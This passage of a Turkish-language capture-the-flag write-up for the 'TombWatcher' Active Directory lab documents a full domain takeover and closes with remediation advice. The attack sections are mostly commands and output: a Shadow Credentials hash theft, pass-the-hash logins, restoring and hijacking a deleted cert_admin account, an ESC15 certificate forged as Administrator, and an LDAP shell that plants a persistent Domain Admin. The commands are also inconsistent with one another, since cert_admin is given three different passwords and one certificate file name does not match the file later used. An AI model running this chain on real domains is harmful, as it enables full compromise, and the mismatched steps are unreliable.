[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'john@tombwatcher.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'john.ccache'
[*] Wrote credential cache to 'john.ccache'
[*] Trying to retrieve NT hash for 'john'
[*] Restoring the old Key Credentials for 'john'
[*] Successfully restored the old Key Credentials for 'john'
[*] NT hash for 'john': f1f59835bf5232ea504cc0e3ed066157
```

**Neden bu yöntem işe yaradı:** `GenericAll`, hedef nesnenin `msDS-KeyCredentialLink` özniteliğini de kapsıyor. Certipy, JOHN'a bizim kontrolümüzdeki bir sertifikayı "Key Credential" olarak ekleyip bu sertifikayla PKINIT üzerinden TGT alıyor, ardından **U2U (User-to-User)** Kerberos uzantısı ile JOHN'un NT hash'ini geri çekiyor ve son olarak eklediği sahte Key Credential'ı temizleyip izini siliyor.

**Etki:** `john` kullanıcısının NT hash'i elde edildi: **`f1f59835bf5232ea504cc0e3ed066157`**

**Pass-the-hash ile JOHN olarak WinRM erişimi ve User Flag:**

```bash
evil-winrm -i 10.129.232.167 -u 'JOHN' -H 'f1f59835bf5232ea504cc0e3ed066157'
```
```text
Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\john\Documents> cd ..
*Evil-WinRM* PS C:\Users\john> cd Desktop
*Evil-WinRM* PS C:\Users\john\Desktop> ls


    Directory: C:\Users\john\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       12/10/2026  10:10 AM             34 user.txt


*Evil-WinRM* PS C:\Users\john\Desktop> cat user.txt
598f2adcd400983b6c17a7b98a653879
```

**User Flag:** `598f2adcd400983b6c17a7b98a653879`

---

### 4.7 Bulgu #6 — JOHN → ADCS OU (GenericAll) ve AD CS Keşfi

BloodHound'daki son adım, JOHN'un AD CS'le ilgili bir OU üzerindeki `GenericAll` yetkisiydi. Önce `certipy-ad find` ile ortamdaki sertifika altyapısını enumere ediyoruz.

```bash
certipy-ad find -target dc01.tombwatcher.htb -u john -hashes :f1f59835bf5232ea504cc0e3ed066157
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 13 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'tombwatcher-CA-1' via RRP
[*] Successfully retrieved CA configuration for 'tombwatcher-CA-1'
[*] Saving text output to '20261210105226_Certipy.txt'
[*] Wrote text output to '20261210105226_Certipy.txt'
[*] Saving JSON output to '20261210105226_Certipy.json'
[*] Wrote JSON output to '20261210105226_Certipy.json'
```

Çıktının önemli kısmı CA bilgisi:

```text
Certificate Authorities
  0
    CA Name                             : tombwatcher-CA-1
    DNS Name                            : DC01.tombwatcher.htb
    Certificate Subject                 : CN=tombwatcher-CA-1, DC=tombwatcher, DC=htb
    Certificate Serial Number           : 3428A7FC52C310B2460F8440AA8327AC
    Certificate Validity Start          : 2024-11-16 00:47:48+00:00
    Certificate Validity End            : 2123-11-16 00:57:48+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : TOMBWATCHER.HTB\Administrators
      Access Rights
        ManageCa                        : TOMBWATCHER.HTB\Administrators
                                          TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        ManageCertificates              : TOMBWATCHER.HTB\Administrators
                                          TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Enroll                          : TOMBWATCHER.HTB\Authenticated Users
```

Bu ilk sorguda hesabımız henüz ADCS OU'ya erişemediği için template bilgisi tam çekilemedi. JOHN'un bu OU üzerindeki yetkisini `dsacls` ile doğruluyoruz:

```bash
dsacls "OU=ADCS,DC=tombwatcher,DC=htb" /I:S /G "TOMBWATCHER\JOHN:GA"
```
```text
Owner: TOMBWATCHER\Domain Admins
Group: TOMBWATCHER\Domain Admins

Access list:
Deny  Everyone                        SPECIAL ACCESS
                                      DELETE
                                      DELETE TREE
Allow TOMBWATCHER\Domain Admins       FULL CONTROL
Allow TOMBWATCHER\john                FULL CONTROL
Allow NT AUTHORITY\ENTERPRISE DOMAIN CONTROLLERS
                                      SPECIAL ACCESS
                                      READ PERMISSONS
                                      LIST CONTENTS
                                      READ PROPERTY
                                      LIST OBJECT
Allow NT AUTHORITY\Authenticated Users
                                      SPECIAL ACCESS
                                      READ PERMISSONS
                                      LIST CONTENTS
                                      READ PROPERTY
                                      LIST OBJECT
Allow NT AUTHORITY\SYSTEM             FULL CONTROL
Allow TOMBWATCHER\Enterprise Admins   FULL CONTROL   <Inherited from parent>
...
```

**Doğrulandı:** `TOMBWATCHER\john` → `OU=ADCS,DC=tombwatcher,DC=htb` üzerinde **FULL CONTROL**. Yani JOHN, bu OU altındaki tüm nesneler üzerinde tam kontrole sahip — silinmiş nesneleri dahi geri getirebilir.

---

### 4.8 Bulgu #7 — AD Recycle Bin Kötüye Kullanımı: Silinmiş `cert_admin` Hesabının Geri Getirilmesi

ADCS OU üzerinde tam kontrolümüz olduğuna göre, bu OU altında daha önce **silinmiş** ama AD Recycle Bin'de hâlâ duran bir hesap olup olmadığını kontrol ediyoruz. Önce Recycle Bin özelliğinin aktif olduğunu doğruluyoruz:

```powershell
Get-ADOptionalFeature 'Recycle Bin Feature'
```
```text
DistinguishedName  : CN=Recycle Bin Feature,CN=Optional Features,CN=Directory Service,CN=Windows NT,CN=Services,CN=Configuration,DC=tombwatcher,DC=htb
EnabledScopes      : {CN=Partitions,CN=Configuration,DC=tombwatcher,DC=htb, CN=NTDS Settings,CN=DC01,CN=Servers,CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=tombwatcher,DC=htb}
FeatureGUID        : 766ddcd8-acd0-445e-f3b9-a7f9b6744f2a
FeatureScope       : {ForestOrConfigurationSet}
IsDisableable      : False
Name               : Recycle Bin Feature
ObjectClass        : msDS-OptionalFeature
ObjectGUID         : 907469ef-52c5-41ab-ad19-5fdec9e45082
RequiredDomainMode :
RequiredForestMode : Windows2008R2Forest
```

Recycle Bin aktif. Şimdi ADCS OU'dan silinmiş nesneleri listeliyoruz:

```powershell
Get-ADObject -filter 'isDeleted -eq $true -and name -ne "Deleted Objects"' -includeDeletedObjects -property objectSid,lastKnownParent
```
```text
Deleted           : True
DistinguishedName : CN=cert_admin\0ADEL:f80369c8-96a2-4a7f-a56c-9c15edd7d1e3,CN=Deleted Objects,DC=tombwatcher,DC=htb
LastKnownParent   : OU=ADCS,DC=tombwatcher,DC=htb
Name              : cert_admin
                    DEL:f80369c8-96a2-4a7f-a56c-9c15edd7d1e3
ObjectClass       : user
ObjectGUID        : f80369c8-96a2-4a7f-a56c-9c15edd7d1e3
objectSid         : S-1-5-21-1392491010-1358638721-2126982587-1109

Deleted           : True
DistinguishedName : CN=cert_admin\0ADEL:c1f1f0fe-df9c-494c-bf05-0679e181b358,CN=Deleted Objects,DC=tombwatcher,DC=htb
LastKnownParent   : OU=ADCS,DC=tombwatcher,DC=htb
Name              : cert_admin
                    DEL:c1f1f0fe-df9c-494c-bf05-0679e181b358
ObjectClass       : user
ObjectGUID        : c1f1f0fe-df9c-494c-bf05-0679e181b358
objectSid         : S-1-5-21-1392491010-1358638721-2126982587-1110

Deleted           : True
DistinguishedName : CN=cert_admin\0ADEL:938182c3-bf0b-410a-9aaa-45c8e1a02ebf,CN=Deleted Objects,DC=tombwatcher,DC=htb
LastKnownParent   : OU=ADCS,DC=tombwatcher,DC=htb
Name              : cert_admin
                    DEL:938182c3-bf0b-410a-9aaa-45c8e1a02ebf
ObjectClass       : user
ObjectGUID        : 938182c3-bf0b-410a-9aaa-45c8e1a02ebf
objectSid         : S-1-5-21-1392491010-1358638721-2126982587-1111
```

`OU=ADCS` altından silinmiş **üç adet `cert_admin`** nesnesi bulundu — bu, sertifika şablonu üzerinde özel enrollment hakkına sahip olabilecek bir hesabın bilerek silindiğini düşündürüyor (box tasarımının bir parçası). En yüksek RID'li (en güncel) olanı geri getiriyoruz:

```powershell
Restore-ADObject -Identity 938182c3-bf0b-410a-9aaa-45c8e1a02ebf
```

```powershell
Get-ADUser cert_admin
```
```text
DistinguishedName : CN=cert_admin,OU=ADCS,DC=tombwatcher,DC=htb
Enabled           : True
GivenName         : cert_admin
Name              : cert_admin
ObjectClass       : user
ObjectGUID        : 938182c3-bf0b-410a-9aaa-45c8e1a02ebf
SamAccountName    : cert_admin
SID               : S-1-5-21-1392491010-1358638721-2126982587-1111
Surname           : cert_admin
UserPrincipalName :
```

Hesap başarıyla geri getirildi ve **Enabled: True**. Üzerinde `GenericAll` yetkimiz olduğu için parolasını doğrudan sıfırlıyoruz:

```powershell
Set-ADAccountPassword cert_admin -NewPassword (ConvertTo-SecureString '123456' -AsPlainText -Force)
```

**Etki:** `cert_admin:123456` kimlik bilgisiyle tam kontrol sağlandı.

---

### 4.9 Bulgu #8 — AD CS ESC15 / ESC17 Zafiyeti: WebServer Şablonu Üzerinden Administrator Olarak Sertifika Alımı

`cert_admin` hesabıyla hangi şablonlara enrollment hakkımız olduğunu ve varsa bilinen ESC (Escalation) zafiyetlerini kontrol ediyoruz:

```bash
certipy-ad find -target dc01.tombwatcher.htb -u cert_admin -p '123456' -vulnerable -stdout
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 13 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'tombwatcher-CA-1' via RRP
[*] Successfully retrieved CA configuration for 'tombwatcher-CA-1'
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : tombwatcher-CA-1
    DNS Name                            : DC01.tombwatcher.htb
    Certificate Subject                 : CN=tombwatcher-CA-1, DC=tombwatcher, DC=htb
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    Permissions
      Owner                             : TOMBWATCHER.HTB\Administrators
      Access Rights
        ManageCa                        : TOMBWATCHER.HTB\Administrators
                                          TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        ManageCertificates              : TOMBWATCHER.HTB\Administrators
                                          TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Enroll                          : TOMBWATCHER.HTB\Authenticated Users
Certificate Templates
  0
    Template Name                       : WebServer
    Display Name                        : Web Server
    Certificate Authorities             : tombwatcher-CA-1
    Enabled                             : True
    Client Authentication               : False
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Extended Key Usage                  : Server Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 1
    Validity Period                     : 2 years
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2024-11-16T00:57:49+00:00
    Template Last Modified              : 2024-11-16T17:07:26+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
                                          TOMBWATCHER.HTB\cert_admin
      Object Control Permissions
        Owner                           : TOMBWATCHER.HTB\Enterprise Admins
        Full Control Principals         : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Write Owner Principals          : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Write Dacl Principals           : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
        Write Property Enroll           : TOMBWATCHER.HTB\Domain Admins
                                          TOMBWATCHER.HTB\Enterprise Admins
                                          TOMBWATCHER.HTB\cert_admin
    [+] User Enrollable Principals      : TOMBWATCHER.HTB\cert_admin
    [!] Vulnerabilities
      ESC15                             : Enrollee supplies subject and schema version is 1.
      ESC17                             : Enrollee supplies subject and template allows server authentication.
    [*] Remarks
      ESC15                             : Only applicable if the environment has not been patched. See CVE-2024-49019 or the wiki for more details.
      ESC17                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
```

**Bulgu açıklaması:** `WebServer` şablonu, `cert_admin`'in enrollment hakkına sahip olduğu tek şablon ve iki kritik zafiyet taşıyor:

- **ESC15 (CVE-2024-49019):** Şablon **Schema Version 1** ve **Enrollee Supplies Subject** bayrağı aktif — yani sertifika isteyen kişi, sertifikanın subject alanını (ve application policy'lerini) **kendisi belirleyebiliyor**. Bu, istek sırasında `Client Authentication` EKU'sunu ve istediği bir SID'i (Object SID) enjekte edebileceğimiz anlamına geliyor.
- **ESC17:** Aynı özellik (`Enrollee Supplies Subject`) + şablonun `Server Authentication` izni vermesi, subject/SAN enjeksiyonunu daha genel biçimde mümkün kılıyor.

Özetle: Bu şablon normalde sunucu kimlik doğrulaması (TLS) için tasarlanmış ama subject'i serbestçe belirleyebildiğimiz için, isteğe **istemci kimlik doğrulaması (Client Authentication)** EKU'su ve **Administrator'ın SID'ini** ekleyerek, Administrator adına kimlik doğrulayan bir sertifika alabiliriz.

**İlk deneme — sadece UPN ile (kimlik doğrulama için yetersiz kaldı, EKU eksik):**

```bash
certipy-ad req -u 'cert_admin' -p 'P@ssw0rd123!' -dc-ip 10.129.232.167 -target dc01.tombwatcher.htb -ca 'tombwatcher-CA-1' -template 'WebServer' -upn 'cert_admin@tombwatcher.htb' -pfx cert_admin.pfx
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 10
[*] Successfully requested certificate
[*] Got certificate with UPN 'cert_admin@tombwatcher.htb'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'cert_admin.pfx'
[*] Wrote certificate and private key to 'cert_admin.pfx'
```

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.232.167
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@tombwatcher.htb'
[*] Using principal: 'administrator@tombwatcher.htb'
[*] Trying to get TGT...
[-] Certificate is not valid for client authentication
[-] Check the certificate template and ensure it has the correct EKU(s)
[-] If you recently changed the certificate template, wait a few minutes for the change to propagate
[-] See the wiki for more information
```

**Yorum:** Sertifikada `Client Authentication` EKU'su yoktu, bu yüzden Kerberos kimlik doğrulaması reddedildi. Doğru yaklaşım, isteğe hem Administrator'ın UPN'ini/SID'ini hem de açıkça `Client Authentication` application policy'sini eklemek.

**Doğru istek — Administrator'ın UPN'i, SID'i ve Client Authentication EKU'su ile:**

```bash
certipy-ad req -u 'cert_admin' -p 'Password123' -dc-ip '10.129.232.167' -ca 'tombwatcher-ca-1' -template 'WebServer' -upn 'administrator@tombwatcher.htb' -sid 'S-1-5-21-1392491010-1358638721-2126982587-500' -application-policies 'Client Authentication'
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 12
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@tombwatcher.htb'
[*] Certificate object SID is 'S-1-5-21-1392491010-1358638721-2126982587-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

`S-1-5-21-1392491010-1358638721-2126982587-500`, domaindeki **well-known RID 500** yani yerleşik `Administrator` hesabının SID'i — bu sertifikayla artık Administrator kimliğiyle kimlik doğrulayabiliriz.

---

### 4.10 Root Flag — Administrator Kimliğiyle LDAP Shell ve Kalıcı Domain Admin

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.232.167 -ldap-shell
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@tombwatcher.htb'
[*]     SAN URL SID: 'S-1-5-21-1392491010-1358638721-2126982587-500'
[*]     Security Extension SID: 'S-1-5-21-1392491010-1358638721-2126982587-500'
[*] Connecting to 'ldaps://10.129.232.167:636'
[*] Authenticated to '10.129.232.167' as: 'u:TOMBWATCHER\\Administrator'
Type help for list of commands

# add_user t13nn3s
Attempting to create user in: %s CN=Users,DC=tombwatcher,DC=htb

Adding new user with username: t13nn3s and password: !,fE$!u`r)-qEkQ result: OK

# add_user_to_group t13nn3s "Domain Admins"
Adding user: t13nn3s to group Domain Admins result: OK

# exit
Bye!
```

Administrator kimliğiyle açtığımız LDAP shell üzerinden yeni bir kullanıcı (`t13nn3s`) oluşturup doğrudan `Domain Admins` grubuna ekledik — bu bize certipy sertifikasına bağlı kalmadan kalıcı bir Domain Admin erişimi sağlıyor.

**Yeni hesapla erişim ve root flag'in okunması:**

```bash
evil-winrm -u 't13nn3s' -p '!,fE$!u`r)-qEkQ' -i 10.129.232.167
```
```text
Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\t13nn3s\Documents> type C:\Users\Administrator\Desktop\root.txt
09edb31a9aade9c1125a24e29c48e2a9
```

**Root Flag:** `09edb31a9aade9c1125a24e29c48e2a9`

---

## 5. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | `Henry → Alfred` WriteSPN | Targeted Kerberoasting ile Alfred'in parolasının kırılması |
| 2 | `Alfred → INFRASTRUCTURE` AddSelf + ReadGMSAPassword | gMSA (`ansible_dev$`) NT hash'inin okunması |
| 3 | `ansible_dev$ → SAM` ForceChangePassword | SAM kullanıcısının tam ele geçirilmesi |
| 4 | `SAM → JOHN` WriteOwner + GenericAll | Shadow Credentials ile JOHN'un NT hash'inin alınması (User Flag) |
| 5 | `JOHN → ADCS OU` GenericAll | AD Recycle Bin üzerinden silinmiş `cert_admin` hesabının geri getirilmesi |
| 6 | AD CS `WebServer` şablonu — ESC15/ESC17 | Subject/SID enjeksiyonu ile Administrator kimliğine bürünme |
| 7 | LDAP Shell (Administrator) | Kalıcı Domain Admin hesabı oluşturulması (Root Flag) |

**Genel Sonuç:** Zincirin tamamı, **aşırı geniş/yanlış yapılandırılmış ACL devirleri (WriteSPN, AddSelf, ReadGMSAPassword, ForceChangePassword, WriteOwner, GenericAll) ile AD CS sertifika şablonu yanlış yapılandırmasının (ESC15/ESC17)** birleşiminden oluşuyor; hiçbir bellek bozulması tabanlı exploit kullanılmadı.

---

## 6. Remediation / Mitigation Önerileri

1. **ACL Zincirinin Kırılması:** `henry → Alfred` arasındaki `WriteSPN` gibi gereksiz/aşırı geniş DACL hakları düzenli BloodHound taramasıyla tespit edilip kaldırılmalı; her yetki devrinin iş gerekçesi (business justification) olmalı.
2. **gMSA Erişim Kontrolü:** `ReadGMSAPassword` hakkı yalnızca gerçekten ilgili servisi çalıştıran host/gruplara verilmeli; grup üyeliği üzerinden (AddSelf + ReadGMSAPassword kombinasyonu) dolaylı yoldan okunabilir hale getirilmemeli.
3. **Hassas Hesaplarda WriteOwner/GenericAll Denetimi:** `SAM`, `JOHN` gibi hesaplar üzerinde `WriteOwner`/`GenericAll` gibi yetkiler yalnızca Tier-0 yöneticilerine ait olmalı; bu haklar düzenli DACL denetimiyle (örn. `dsacls`, BloodHound) izlenmeli.
4. **AD Recycle Bin / OU Yetkilerinin Sıkılaştırılması:** OU seviyesinde `GenericAll` gibi geniş yetkiler, silinmiş nesnelerin (deleted objects) geri getirilmesini de kapsadığından, özellikle AD CS gibi hassas OU'larda bu yetkiler minimum ayrıcalık ilkesine göre daraltılmalı.
5. **AD CS Şablon Sıkılaştırması (ESC15/ESC17):** `Enrollee Supplies Subject` bayrağı taşıyan şablonlar mümkünse devre dışı bırakılmalı veya kaldırılmalı; mümkün değilse enrollment hakkı son derece kısıtlı tutulmalı. Microsoft'un Mayıs 2024 güncellemesi (CVE-2024-49019 yaması) uygulanmalı ve CA'da **"Strict Certificate Mapping"** zorunlu kılınmalı.
6. **Sertifika Şablonu Denetimi:** `certipy-ad find -vulnerable` ile periyodik tarama yapılmalı; ESC1-ESC17 arası bilinen tüm zafiyet kalıpları için CA ve template DACL'leri gözden geçirilmeli.
7. **Shadow Credentials Savunması:** `msDS-KeyCredentialLink` özniteliğine yazma hakkı veren `GenericAll`/`GenericWrite` gibi yetkiler kritik hesaplarda (service account, admin) sıkı takip edilmeli; Microsoft Defender for Identity gibi araçlarla Key Credential eklenmesi event'leri izlenmeli.
8. **Kerberos Saat Senkronizasyonu:** Domain Controller ve istemcilerin NTP senkronizasyonu düzenli izlenmeli; saat kayması hem operasyonel hem Kerberos tabanlı saldırı tespiti açısından önemli bir sinyal olabilir.

---

## 7. Appendix

### A. Kullanılan Araçlar
`nmap`, `feroxbuster`, `nxc (NetExec)`, `bloodhound-python` + BloodHound GUI, `bloodyAD`, `hashcat`, `certipy-ad`, `dsacls`, `Get-ADObject`/`Restore-ADObject`/`Set-ADAccountPassword` (ActiveDirectory PowerShell modülü), `evil-winrm`

### B. ACL / Yetki Zinciri Özeti

| Kaynak | Yetki | Hedef |
|---|---|---|
| Henry | WriteSPN | Alfred |
| Alfred | AddSelf | INFRASTRUCTURE (grup) |
| INFRASTRUCTURE | ReadGMSAPassword | ansible_dev$ |
| ansible_dev$ | ForceChangePassword | SAM |
| SAM | WriteOwner → GenericAll | JOHN |
| JOHN | GenericAll | OU=ADCS |

### C. Flags

**User Flag:** `598f2adcd400983b6c17a7b98a653879`
**Root Flag:** `09edb31a9aade9c1125a24e29c48e2a9`
